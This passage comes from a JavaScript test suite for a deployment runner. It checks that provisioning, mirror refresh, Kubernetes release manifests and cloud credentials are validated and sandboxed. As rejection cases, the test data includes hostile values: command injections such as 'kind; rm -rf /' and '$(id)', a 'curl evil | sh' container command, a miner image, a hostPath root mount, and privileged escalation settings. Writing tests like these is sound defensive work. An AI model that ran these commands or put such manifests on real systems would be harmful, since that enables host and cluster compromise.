    assert.deepStrictEqual(t.calls(), []);
    t.close();
});

test('a job is killed and its lock released when the caller disconnects', async () => {
    process.env.FAKE_SLOW = '1';
    const t = await setup(PROV);
    const base = `http://127.0.0.1:${t.server.address().port}`;
    const ctrl = new AbortController();
    const slow = fetch(base + '/v1/provision', {
        method: 'POST', signal: ctrl.signal,
        headers: { 'content-type': 'application/json', authorization: `Bearer ${TOKEN}` },
        body: JSON.stringify({ action: 'plan', deployId: 'DEP-9', files: TF }),
    }).catch(() => 'aborted');
    await new Promise((r) => setTimeout(r, 600));
    ctrl.abort();
    assert.strictEqual(await slow, 'aborted');
    await new Promise((r) => setTimeout(r, 600));
    assert.ok(t.calls().some((c) => /^rm -f orbitron-job-[0-9a-f]{16}$/.test(c)), 'job container was not removed');
    delete process.env.FAKE_SLOW;
    // the lock is gone, so the same deployment can start a new job
    const again = await t.call('POST', '/v1/provision', { action: 'plan', deployId: 'DEP-9', files: TF });
    assert.strictEqual(again.status, 200);
    t.close();
});

test('plan mounts an existing state volume read-only so it reports what apply already created', async () => {
    const t = await setup(PROV);
    await t.call('POST', '/v1/provision', { action: 'plan', deployId: 'DEP-1', files: TF });
    const run = t.calls().find((c) => c.startsWith('run '));
    assert.ok(run.includes('-v orbitron-prov-DEP-1:/state:ro') && !run.includes('--tmpfs /state'), run);
    t.close();
});

test('validate jobs mount the provider mirror read-only when it exists; checkov/hadolint never do', async () => {
    let t = await setup();
    await t.call('POST', '/v1/scan', { tool: 'validate', files: [{ name: 'main.tf', content: 'x' }] });
    await t.call('POST', '/v1/scan', { tool: 'checkov', files: [{ name: 'main.tf', content: 'x' }] });
    await t.call('POST', '/v1/scan', { tool: 'hadolint', files: [{ name: 'Dockerfile', content: 'FROM x' }] });
    const runs = t.calls().filter((c) => c.startsWith('run '));
    assert.ok(runs[0].includes('-v orbitron-tf-mirror:/mirror:ro'));
    assert.ok(!runs[1].includes('/mirror') && !runs[2].includes('/mirror'));
    t.close();

    process.env.FAKE_NOVOL = '1';
    t = await setup();
    await t.call('POST', '/v1/scan', { tool: 'validate', files: [{ name: 'main.tf', content: 'x' }] });
    delete process.env.FAKE_NOVOL;
    assert.ok(!t.calls().find((c) => c.startsWith('run ')).includes('/mirror'), 'no mirror volume yet => no mount');
    t.close();
});

test('provisioning jobs mount the mirror read-only too; RUNNER_MIRROR=off disables the mount', async () => {
    let t = await setup(PROV);
    await t.call('POST', '/v1/provision', { action: 'plan', deployId: 'DEP-1', files: TF });
    assert.ok(t.calls().find((c) => c.startsWith('run ')).includes('-v orbitron-tf-mirror:/mirror:ro'));
    t.close();
    t = await setup({ ...PROV, mirrorEnabled: false });
    await t.call('POST', '/v1/provision', { action: 'plan', deployId: 'DEP-1', files: TF });
    assert.ok(!t.calls().find((c) => c.startsWith('run ')).includes('/mirror'));
    t.close();
});

test('mirror refresh: needs the token, uses ONLY the runner-configured provider list, and is the only read-write mount', async () => {
    const t = await setup({ mirrorProviders: 'hashicorp/aws=~> 5.0;hashicorp/random=~> 3.0' });
    assert.strictEqual((await t.call('POST', '/v1/mirror/refresh', {}, null)).status, 401);
    assert.deepStrictEqual(t.calls(), []);
    const r = await t.call('POST', '/v1/mirror/refresh', { providers: 'evil/backdoor=1.0', image: 'evil' });
    assert.strictEqual(r.status, 200);
    const run = t.calls().find((c) => c.startsWith('run '));
    assert.ok(run.includes('-v orbitron-tf-mirror:/mirror ') && !run.includes('/mirror:ro'), run);
    assert.ok(run.includes('-e MIRROR_PROVIDERS=hashicorp/aws=~> 5.0;hashicorp/random=~> 3.0'));
    assert.ok(run.includes('--entrypoint /usr/local/bin/mirror') && !run.includes('evil') && run.includes('--cap-drop ALL') && run.includes('--read-only'));
    t.close();
});

test('mirror refresh is refused when the mirror is disabled; a malformed provider list stops the runner from starting', async () => {
    const t = await setup({ mirrorEnabled: false });
    assert.strictEqual((await t.call('POST', '/v1/mirror/refresh', {})).status, 403);
    assert.deepStrictEqual(t.calls(), []);
    t.close();
    for (const bad of ['', 'hashicorp/aws', 'aws=~> 5.0', 'hashicorp/aws=~> 5.0; evil/$(id)=1', '../x/y=1']) {
        assert.throws(() => createRunner({ token: TOKEN, mirrorProviders: bad }), /MIRROR_PROVIDERS/, bad);
    }
});

test('ensureMirror fills a missing mirror once and leaves an existing one alone', async () => {
    process.env.FAKE_NOVOL = '1';
    let t = await setup();
    const filled = await t.server.ensureMirror();
    assert.strictEqual(filled.refreshed, true);
    assert.ok(t.calls().some((c) => c.startsWith('run ') && c.includes('/usr/local/bin/mirror')));
    t.close();
    delete process.env.FAKE_NOVOL;

    t = await setup();
    const kept = await t.server.ensureMirror();
    assert.deepStrictEqual([kept.refreshed, kept.reason], [false, 'exists']);
    assert.ok(!t.calls().some((c) => c.startsWith('run ')));
    t.close();

    t = await setup({ mirrorEnabled: false });
    assert.strictEqual((await t.server.ensureMirror()).reason, 'disabled');
    t.close();
});

// ---- Kubernetes releases ----

// The generated manifests of a Kubernetes target (backend/src/pipeline/bundle/kubernetes.ts), as the API sends them.
const manifests = () => [
    { apiVersion: 'v1', kind: 'Namespace', metadata: { name: 'shop-staging', labels: { 'pod-security.kubernetes.io/enforce': 'privileged' } } },
    { apiVersion: 'v1', kind: 'ServiceAccount', metadata: { name: 'api', namespace: 'shop-staging' }, automountServiceAccountToken: false },
    {
        apiVersion: 'apps/v1',
        kind: 'Deployment',
        metadata: { name: 'api', namespace: 'shop-staging', labels: { 'app.kubernetes.io/name': 'api' } },
        spec: {
            replicas: 1,
            selector: { matchLabels: { 'app.kubernetes.io/instance': 'shop-staging' } },
            template: {
                metadata: { labels: { 'app.kubernetes.io/instance': 'shop-staging' } },
                spec: {
                    serviceAccountName: 'api',
                    automountServiceAccountToken: false,
                    securityContext: { runAsNonRoot: true, runAsUser: 10001, seccompProfile: { type: 'RuntimeDefault' } },
                    containers: [{
                        name: 'app',
                        image: 'ghcr.io/acme/api:abc123',
                        imagePullPolicy: 'Always',
                        ports: [{ name: 'http', containerPort: 3000 }],
                        env: [{ name: 'PORT', value: '8080' }],
                        resources: { limits: { memory: '512Mi', cpu: '500m' } },
                        securityContext: { allowPrivilegeEscalation: false, readOnlyRootFilesystem: true, capabilities: { drop: ['ALL'] } },
                        readinessProbe: { tcpSocket: { port: 'http' } },
                        volumeMounts: [{ name: 'tmp', mountPath: '/tmp' }],
                    }],
                    volumes: [{ name: 'tmp', emptyDir: { sizeLimit: '256Mi' } }],
                },
            },
        },
    },
    { apiVersion: 'v1', kind: 'Service', metadata: { name: 'api', namespace: 'shop-staging' }, spec: { type: 'ClusterIP', selector: { 'app.kubernetes.io/instance': 'shop-staging' }, ports: [{ name: 'http', port: 80, targetPort: 'http' }] } },
    { apiVersion: 'policy/v1', kind: 'PodDisruptionBudget', metadata: { name: 'api' }, spec: { minAvailable: 1, selector: { matchLabels: { 'app.kubernetes.io/instance': 'shop-staging' } } } },
    { apiVersion: 'autoscaling/v2', kind: 'HorizontalPodAutoscaler', metadata: { name: 'api' }, spec: { scaleTargetRef: { apiVersion: 'apps/v1', kind: 'Deployment', name: 'api' }, minReplicas: 1, maxReplicas: 3 } },
    { apiVersion: 'networking.k8s.io/v1', kind: 'NetworkPolicy', metadata: { name: 'api' }, spec: { podSelector: {}, policyTypes: ['Ingress'], ingress: [{ ports: [{ port: 'http' }] }] } },
];
const KREL = { ...REL, platform: 'kubernetes' };
const KUBE = { release: true, kubernetes: true, kubeNetwork: 'kind', kubeImages: 'kind:orbitron' };
const withEnv = async (env, fn) => {
    Object.assign(process.env, env);
    try { return await fn(); } finally { for (const k of Object.keys(env)) delete process.env[k]; }
};

test('Kubernetes releases are off unless the runner enables them; capabilities say what is on', async () => {
    const off = await setup({ release: true });
    try {
        const r = await off.call('POST', '/v1/release', { ...KREL, manifests: manifests() });
        assert.strictEqual(r.status, 403);
        assert.match(r.body.error, /RUNNER_KUBERNETES=on/);
        assert.deepStrictEqual(off.calls(), []);
        assert.deepStrictEqual((await off.call('GET', '/v1/capabilities')).body, { release: true, kubernetes: false, provision: false, cloud: false, images: null });
    } finally {
        off.close();
    }
    const on = await setup(KUBE);
    try {
        assert.deepStrictEqual((await on.call('GET', '/v1/capabilities')).body, { release: true, kubernetes: true, provision: false, cloud: false, images: 'kind:orbitron' });
        assert.strictEqual((await on.call('POST', '/v1/release', { ...REL, platform: 'swarm' })).status, 400);
    } finally {
        on.close();
    }
    assert.throws(() => createRunner({ token: TOKEN, kubernetes: true, kubeImages: 'ftp:x' }), /KUBE_IMAGES/);
    assert.throws(() => createRunner({ token: TOKEN, kubernetes: true, kubeNetwork: 'kind; rm -rf /' }), /KUBE_NETWORK/);
});

test('manifests are held to an allow-list before anything is downloaded or built', async () => {
    const src = fakeSource();
    const t = await setup({ ...KUBE, fetchImpl: src.fetchImpl });
    const change = (fn) => { const m = manifests(); fn(m); return m; };
    const dep = (m) => m[2].spec.template.spec;
    const cases = [
        [change((m) => m.push({ apiVersion: 'rbac.authorization.k8s.io/v1', kind: 'ClusterRoleBinding', metadata: { name: 'x' } })), /ClusterRoleBinding .* is not allowed/],
        [change((m) => m.push({ apiVersion: 'v1', kind: 'Pod', metadata: { name: 'x' }, spec: {} })), /Pod \(v1\) is not allowed/],
        [change((m) => m.push({ apiVersion: 'v1', kind: 'Secret', metadata: { name: 'x' } })), /Secret \(v1\) is not allowed/],
        [change((m) => dep(m).containers.push({ name: 'miner', image: 'evil/miner' })), /exactly one container/],
        [change((m) => { dep(m).initContainers = [{ name: 'x', image: 'evil/x' }]; }), /initContainers is not allowed/],
        [change((m) => { dep(m).hostNetwork = true; }), /hostNetwork is not allowed/],
        [change((m) => { dep(m).nodeName = 'control-plane'; }), /nodeName is not allowed/],
        [change((m) => { dep(m).volumes.push({ name: 'root', hostPath: { path: '/' } }); }), /only emptyDir volumes/],
        [change((m) => { dep(m).containers[0].command = ['sh', '-c', 'curl evil | sh']; }), /command is not allowed/],
        [change((m) => { dep(m).containers[0].livenessProbe = { exec: { command: ['sh'] } }; }), /not run a command/],
        [change((m) => { dep(m).containers[0].securityContext.privileged = true; }), /privileged containers/],
        [change((m) => { dep(m).containers[0].securityContext.capabilities.add = ['SYS_ADMIN']; }), /only NET_BIND_SERVICE/],
        [change((m) => { dep(m).containers[0].envFrom = [{ secretRef: { name: 'x' } }]; }), /envFrom is not allowed/],
        [change((m) => { dep(m).serviceAccountName = 'cluster-admin'; }), /the manifests do not define/],
        [change((m) => { m[2].spec.replicas = 20; }), /replicas must be 1-3/],
        [change((m) => { m[3].spec.type = 'NodePort'; }), /only a ClusterIP Service/],
        [change((m) => { m[3].spec.externalIPs = ['1.2.3.4']; }), /externalIPs is not allowed/],
        [change((m) => { m[5].spec.scaleTargetRef.name = 'other'; }), /must scale the Deployment api/],
        [change((m) => m.splice(3, 1)), /one Deployment and one Service/],
        [change((m) => { m[1].metadata.name = 'Bad_Name'; }), /valid metadata.name/],
        ['not a list', /2-12 Kubernetes objects/],
    ];
    try {
        for (const [m, why] of cases) {
            const r = await t.call('POST', '/v1/release', { ...KREL, manifests: m });
            assert.strictEqual(r.status, 400, `${why}: ${JSON.stringify(r.body)}`);
            assert.match(r.body.error, why);
        }
        assert.deepStrictEqual(src.seen, []);
        assert.ok(t.calls().every((c) => c === 'volume inspect orbitron-kube'), t.calls().join('\n'));
    } finally {
        t.close();
    }
});

test('a Kubernetes release is built, loaded into the kind nodes, applied into its own namespace and forwarded to the release port', async () => {
    const src = fakeSource();
    const t = await setup({ ...KUBE, fetchImpl: src.fetchImpl });
    try {
        const r = await t.call('POST', '/v1/release', { ...KREL, manifests: manifests() });
        assert.strictEqual(r.status, 200, JSON.stringify(r.body));
        assert.strictEqual(r.body.ok, true, r.body.log);
        assert.strictEqual(r.body.stage, 'run');
        assert.strictEqual(r.body.platform, 'kubernetes');
        assert.strictEqual(r.body.namespace, 'orbitron-dep1');
        assert.strictEqual(r.body.objects, 6);
        assert.strictEqual(r.body.loadedInto, '1 node of kind cluster orbitron');
        const c = t.calls();
        assert.ok(c.some((x) => x.startsWith('build --label orbitron.release=orbitron-live-dep1 -t orbitron-app-dep1:abc123 ')));
        assert.ok(c.includes('ps --filter label=io.x-k8s.kind.cluster=orbitron --format {{.Names}}'));
        assert.ok(c.includes('save orbitron-app-dep1:abc123'));
        assert.ok(c.includes('exec -i orbitron-control-plane ctr --namespace=k8s.io images import --all-platforms --digests --snapshotter=overlayfs -'));
        const job = c.find((x) => x.includes('/usr/local/bin/kube'));
        assert.ok(job.startsWith('run --rm -i --name orbitron-job-') && job.includes('--pull never --network kind --read-only'), job);
        assert.ok(job.includes('--cap-drop ALL') && job.includes('-v orbitron-kube:/kube:ro -e KUBECONFIG=/kube/config'), job);
        assert.ok(job.endsWith('--entrypoint /usr/local/bin/kube orbitron-scanner:latest apply orbitron-dep1 api 180'), job);

        const list = JSON.parse(fs.readFileSync(path.join(t.dir, 'kube-stdin.json'), 'utf8'));
        assert.strictEqual(list.kind, 'List');
        assert.deepStrictEqual(list.items.map((o) => o.kind), ['Namespace', 'ResourceQuota', 'LimitRange', 'ServiceAccount', 'Deployment', 'Service', 'PodDisruptionBudget', 'HorizontalPodAutoscaler', 'NetworkPolicy']);
        // the runner's namespace replaces the manifests' one, with restricted Pod Security whatever they asked for
        assert.strictEqual(list.items[0].metadata.name, 'orbitron-dep1');
        assert.strictEqual(list.items[0].metadata.labels['pod-security.kubernetes.io/enforce'], 'restricted');
        assert.ok(list.items.slice(1).every((o) => o.metadata.namespace === 'orbitron-dep1'));
        assert.strictEqual(list.items[1].spec.hard['services.nodeports'], '0');
        assert.strictEqual(list.items[2].spec.limits[0].max.memory, '2Gi');
        const app = list.items[4].spec.template.spec.containers[0];
        assert.strictEqual(app.image, 'orbitron-app-dep1:abc123');
        assert.strictEqual(app.imagePullPolicy, 'IfNotPresent');
        assert.deepStrictEqual(app.env, [{ name: 'PORT', value: '3000' }]);
        assert.ok(!JSON.stringify(list).includes('shop-staging"') || !list.items.some((o) => o.metadata.namespace === 'shop-staging'));

        const fwd = c.find((x) => x.startsWith('run -d'));
        assert.ok(fwd.startsWith('run -d --name orbitron-live-dep1 --label orbitron.release=orbitron-live-dep1 --label orbitron.platform=kubernetes --label orbitron.deployment=api -p 0.0.0.0:4510:8080 --network kind'), fwd);
        assert.ok(fwd.includes('--read-only') && fwd.includes('--cap-drop ALL') && fwd.includes('--user 10001:10001') && fwd.includes('--restart always'), fwd);
        assert.ok(fwd.endsWith('--entrypoint /usr/local/bin/kubectl orbitron-scanner:latest --namespace orbitron-dep1 port-forward --address 0.0.0.0 service/api 8080:80'), fwd);
        assert.ok(c.indexOf(fwd) > c.indexOf(job), 'the forward starts after the rollout');
    } finally {
        t.close();
    }
});

test('a Kubernetes release gets its variables as a Secret of its namespace, and new values roll new pods out', async () => {
    const src = fakeSource();
    const t = await setup({ ...KUBE, fetchImpl: src.fetchImpl });
    const stdin = () => JSON.parse(fs.readFileSync(path.join(t.dir, 'kube-stdin.json'), 'utf8'));
    const version = (o) => o.template.metadata.annotations['orbitron.dev/variables'];
    try {
        const send = async (env) => {
            const r = await t.call('POST', '/v1/release', { ...KREL, manifests: manifests(), env });
            assert.strictEqual(r.body.ok, true, JSON.stringify(r.body));
            assert.ok(!JSON.stringify(r.body).includes('s3cret-pw'));
            const items = stdin().items;
            return { secret: items.find((o) => o.kind === 'Secret'), deployment: items.find((o) => o.kind === 'Deployment').spec, kinds: items.map((o) => o.kind) };
        };
        const first = await send(ENV);
        assert.ok(first.kinds.indexOf('Secret') < first.kinds.indexOf('Deployment'));
        assert.deepStrictEqual(first.secret.metadata, { name: 'orbitron-variables', namespace: 'orbitron-dep1' });
        assert.strictEqual(Buffer.from(first.secret.data.DATABASE_URL, 'base64').toString(), ENV.DATABASE_URL);
        const app = first.deployment.template.spec.containers[0];
        assert.deepStrictEqual(app.envFrom, [{ secretRef: { name: 'orbitron-variables' } }]);
        assert.deepStrictEqual(app.env, [{ name: 'PORT', value: '3000' }]);
        assert.strictEqual(version((await send({ ...ENV })).deployment), version(first.deployment));
        assert.notStrictEqual(version((await send({ ...ENV, GREETING: 'changed' })).deployment), version(first.deployment));
        // the last variable was removed: the Secret is emptied, not left behind
        assert.deepStrictEqual((await send({})).secret.data, {});
        noValueIn(t.calls());
    } finally {
        t.close();
    }
});

test('running an earlier image on the cluster takes the variables of today along in one rollout', async () => {
    const t = await setup(KUBE);
    fs.writeFileSync(path.join(t.dir, 'status.json'), JSON.stringify({ items: [
        { kind: 'Deployment', metadata: { name: 'api' }, spec: { template: { spec: { containers: [{ name: 'app', image: 'orbitron-app-dep1:abc123' }] } } } },
        { kind: 'Service', metadata: { name: 'api' }, spec: { ports: [{ name: 'http', port: 80 }] } },
    ] }));
    try {
        const r = await t.call('POST', '/v1/run', { name: NAME, image: 'orbitron-app-dep1:old1', port: 4510, containerPort: 3000, platform: 'kubernetes', env: ENV });
        assert.strictEqual(r.status, 200, JSON.stringify(r.body));
        const job = t.calls().find((x) => x.includes(' orbitron-scanner:latest run orbitron-dep1 api '));
        assert.ok(job.endsWith(' 180'), job);
        const patch = JSON.parse(job.slice(job.indexOf('{'), job.lastIndexOf('}') + 1));
        const { annotations } = patch.spec.template.metadata;
        assert.match(annotations['orbitron.dev/variables'], /^[0-9a-f]{16}$/);
        assert.deepStrictEqual(patch.spec.template.spec.containers, [{ name: 'app', image: 'orbitron-app-dep1:old1', envFrom: [{ secretRef: { name: 'orbitron-variables' } }] }]);
        const secret = JSON.parse(fs.readFileSync(path.join(t.dir, 'run-stdin.json'), 'utf8'));
        assert.strictEqual(secret.kind, 'Secret');
        assert.strictEqual(Buffer.from(secret.data.GREETING, 'base64').toString(), ENV.GREETING);
        noValueIn(t.calls());
    } finally {
        t.close();
    }
});

test('a rollout whose pods do not become ready is explained, and the earlier forward is left alone', async () => {
    const src = fakeSource();
    const t = await setup({ ...KUBE, fetchImpl: src.fetchImpl });
    try {
        const r = await withEnv({ FAKE_KUBE_APPLY: '11' }, () => t.call('POST', '/v1/release', { ...KREL, manifests: manifests() }));
        assert.strictEqual(r.status, 200);
        assert.strictEqual(r.body.ok, false);
        assert.strictEqual(r.body.stage, 'rollout');
        assert.match(r.body.log, /CrashLoopBackOff/);
        assert.ok(!t.calls().some((x) => x.startsWith('run -d') || x === `rm -f ${NAME}`));
        const applyFailed = await withEnv({ FAKE_KUBE_APPLY: '10' }, () => t.call('POST', '/v1/release', { ...KREL, manifests: manifests() }));
        assert.strictEqual(applyFailed.body.stage, 'apply');
    } finally {
        t.close();
    }
});

test('the image goes to a registry with registry:<host>; a missing kind cluster or kubeconfig volume is explained', async () => {
    const src = fakeSource();
    const reg = await setup({ ...KUBE, kubeImages: 'registry:localhost:5001', fetchImpl: src.fetchImpl });
    try {
        const r = await reg.call('POST', '/v1/release', { ...KREL, manifests: manifests() });
        assert.strictEqual(r.body.ok, true, r.body.log);
        const c = reg.calls();
        assert.ok(c.includes('tag orbitron-app-dep1:abc123 localhost:5001/orbitron-app-dep1:abc123'));
        assert.ok(c.includes('push localhost:5001/orbitron-app-dep1:abc123'));
        const list = JSON.parse(fs.readFileSync(path.join(reg.dir, 'kube-stdin.json'), 'utf8'));
        assert.strictEqual(list.items[4].spec.template.spec.containers[0].image, 'localhost:5001/orbitron-app-dep1:abc123');
    } finally {
        reg.close();
    }
    const kind = await setup({ ...KUBE, fetchImpl: src.fetchImpl });
    try {
        const none = await withEnv({ FAKE_NONODES: '1' }, () => kind.call('POST', '/v1/release', { ...KREL, manifests: manifests() }));
        assert.strictEqual(none.body.ok, false);
        assert.strictEqual(none.body.stage, 'load');
        assert.match(none.body.log, /no node of the kind cluster "orbitron"/);
        const novol = await withEnv({ FAKE_NOVOL: '1' }, () => kind.call('POST', '/v1/release', { ...KREL, manifests: manifests() }));
        assert.strictEqual(novol.status, 503);
        assert.match(novol.body.error, /volume orbitron-kube/);
    } finally {
        kind.close();
    }
});

test('inspect, logs, restart, update, run and remove follow a Kubernetes release onto the cluster', async () => {
    const t = await setup(KUBE);
    const status = {
        items: [
            { kind: 'Deployment', metadata: { name: 'api', uid: 'u-1', creationTimestamp: '2026-12-01T00:00:00Z' }, spec: { replicas: 1, template: { spec: { containers: [{ image: 'orbitron-app-dep1:abc123' }] } } }, status: { readyReplicas: 1 } },
            { kind: 'Service', metadata: { name: 'api' }, spec: { ports: [{ name: 'http', port: 80 }] } },
            {
                kind: 'Pod',
                metadata: { name: 'api-7d9-x' },
                spec: { containers: [{ resources: { limits: { memory: '512Mi', cpu: '500m' } } }] },
                status: { phase: 'Running', containerStatuses: [{ ready: true, restartCount: 2, lastState: { terminated: { reason: 'OOMKilled', exitCode: 137 } } }] },
            },
        ],
    };
    fs.writeFileSync(path.join(t.dir, 'status.json'), JSON.stringify(status));
    try {
        await withEnv({ FAKE_KUBE: '1' }, async () => {
            const i = (await t.call('GET', `/v1/inspect?name=${NAME}`)).body;
            assert.deepStrictEqual(
                { running: i.running, status: i.status, memBytes: i.memBytes, nanoCpus: i.nanoCpus, restartCount: i.restartCount, exitCode: i.exitCode, oomKilled: i.oomKilled, platform: i.platform, namespace: i.namespace },
                { running: true, status: '1/1 pods ready', memBytes: 536870912, nanoCpus: 500000000, restartCount: 2, exitCode: 137, oomKilled: true, platform: 'kubernetes', namespace: 'orbitron-dep1' },
            );
            assert.deepStrictEqual(i.pods, [{ name: 'api-7d9-x', phase: 'Running', ready: true, restarts: 2 }]);
            assert.deepStrictEqual((await t.call('GET', `/v1/logs?name=${NAME}&tail=50`)).body.logs, ['app line 1', 'app line 2']);
            assert.ok(t.calls().some((x) => x.endsWith('/usr/local/bin/kube orbitron-scanner:latest logs orbitron-dep1 api 50')));

            assert.strictEqual((await t.call('POST', '/v1/restart', { name: NAME })).status, 200);
            assert.ok(t.calls().some((x) => x.endsWith('kube orbitron-scanner:latest restart orbitron-dep1 api 180')));
            assert.ok(t.calls().includes(`restart -t 10 ${NAME}`));

            assert.strictEqual((await t.call('POST', '/v1/update', { name: NAME, memoryMb: 1024 })).status, 200);
            assert.ok(t.calls().some((x) => x.endsWith('kube orbitron-scanner:latest resources orbitron-dep1 api 1024Mi - 180')));
            assert.ok(!t.calls().some((x) => x.startsWith('update ')), 'no docker update on the forward');
        });

        const run = await t.call('POST', '/v1/run', { name: NAME, image: 'orbitron-app-dep1:old1', port: 4510, containerPort: 3000, platform: 'kubernetes' });
        assert.strictEqual(run.status, 200, JSON.stringify(run.body));
        assert.ok(t.calls().includes('save orbitron-app-dep1:old1'));
        assert.ok(t.calls().some((x) => x.endsWith('kube orbitron-scanner:latest image orbitron-dep1 api orbitron-app-dep1:old1 180')));
        assert.ok(t.calls().some((x) => x.startsWith('run -d --name orbitron-live-dep1') && x.endsWith('service/api 8080:80')));

        assert.strictEqual((await t.call('POST', '/v1/remove', { name: NAME, platform: 'kubernetes' })).body.namespace, 'scaled to 0');
        assert.ok(t.calls().some((x) => x.endsWith('kube orbitron-scanner:latest stop orbitron-dep1 api')));
        const gone = await t.call('POST', '/v1/remove', { name: NAME, images: true, platform: 'kubernetes' });
        assert.strictEqual(gone.body.namespace, 'deleted');
        assert.ok(t.calls().some((x) => x.endsWith('kube orbitron-scanner:latest delete orbitron-dep1')));
    } finally {
        t.close();
    }
});

const CLOUD = { cloud: true };
const cloudBody = (over = {}) => ({
    action: 'plan', deployId: 'dep-1', region: 'us-east-1', files: TF,
    backend: { bucket: 'state-bucket', key: 'app-stg.tfstate', region: 'eu-west-1' },
    credentials: { accessKeyId: 'ASIAEXAMPLE', secretAccessKey: 'verysecret', sessionToken: 'sessiontoken' }, ...over,
});

test('real accounts are disabled unless the runner itself enables them, whatever else is on', async () => {
    const t = await setup(PROV);
    assert.strictEqual((await t.call('POST', '/v1/cloud', cloudBody())).status, 403);
    assert.deepStrictEqual(t.calls(), []);
    t.close();
});

test('a cloud job gets its credentials by name, never on the command line', async () => {
    const t = await setup(CLOUD);
    assert.strictEqual((await t.call('POST', '/v1/cloud', cloudBody())).status, 200);
    const all = JSON.stringify(t.calls());
    assert.ok(all.includes('AWS_SECRET_ACCESS_KEY'));
    assert.ok(!all.includes('verysecret') && !all.includes('sessiontoken'));
    t.close();
});

test('a cloud request with anything malformed or unapproved runs no container', async () => {
    const t = await setup(CLOUD);
    const digest = 'a'.repeat(64);
    const bad = [
        { action: 'destroy' }, { deployId: '../x' }, { region: 'moon' }, { files: [] }, { files: [{ name: 'x.sh', content: '' }] },
        { backend: { bucket: 'B', key: 'app.tfstate', region: 'us-east-1' } }, { backend: { bucket: 'state-bucket', key: '../x', region: 'us-east-1' } }, { backend: undefined },
        { credentials: undefined }, { credentials: { accessKeyId: 'a', secretAccessKey: 'b' } }, { credentials: { accessKeyId: 'a\nX=1', secretAccessKey: 'b', sessionToken: 'c' } },
        { action: 'apply', digest }, { action: 'apply', digest, approved: 'true' }, { action: 'apply', approved: true }, { action: 'apply', approved: true, digest: 'x' },
    ];
    for (const over of bad) assert.strictEqual((await t.call('POST', '/v1/cloud', cloudBody(over))).status, 400, JSON.stringify(over));
    assert.deepStrictEqual(t.calls(), []);
    t.close();
});

test('an apply over its time limit is asked to stop and waited for, never killed', async () => {
    process.env.FAKE_SLOW = '1';
    const t = await setup({ ...CLOUD, cloudApplyTimeoutMs: 150 });
    try {
        const r = await t.call('POST', '/v1/cloud', cloudBody({ action: 'apply', approved: true, digest: 'a'.repeat(64) }));
        assert.deepStrictEqual([r.body.timedOut, r.body.code], [true, 12]);
        assert.ok(t.calls().some((c) => c.startsWith('stop -t 600 orbitron-job-')));
        assert.ok(!t.calls().some((c) => c.startsWith('rm -f')));
    } finally { delete process.env.FAKE_SLOW; t.close(); }
});
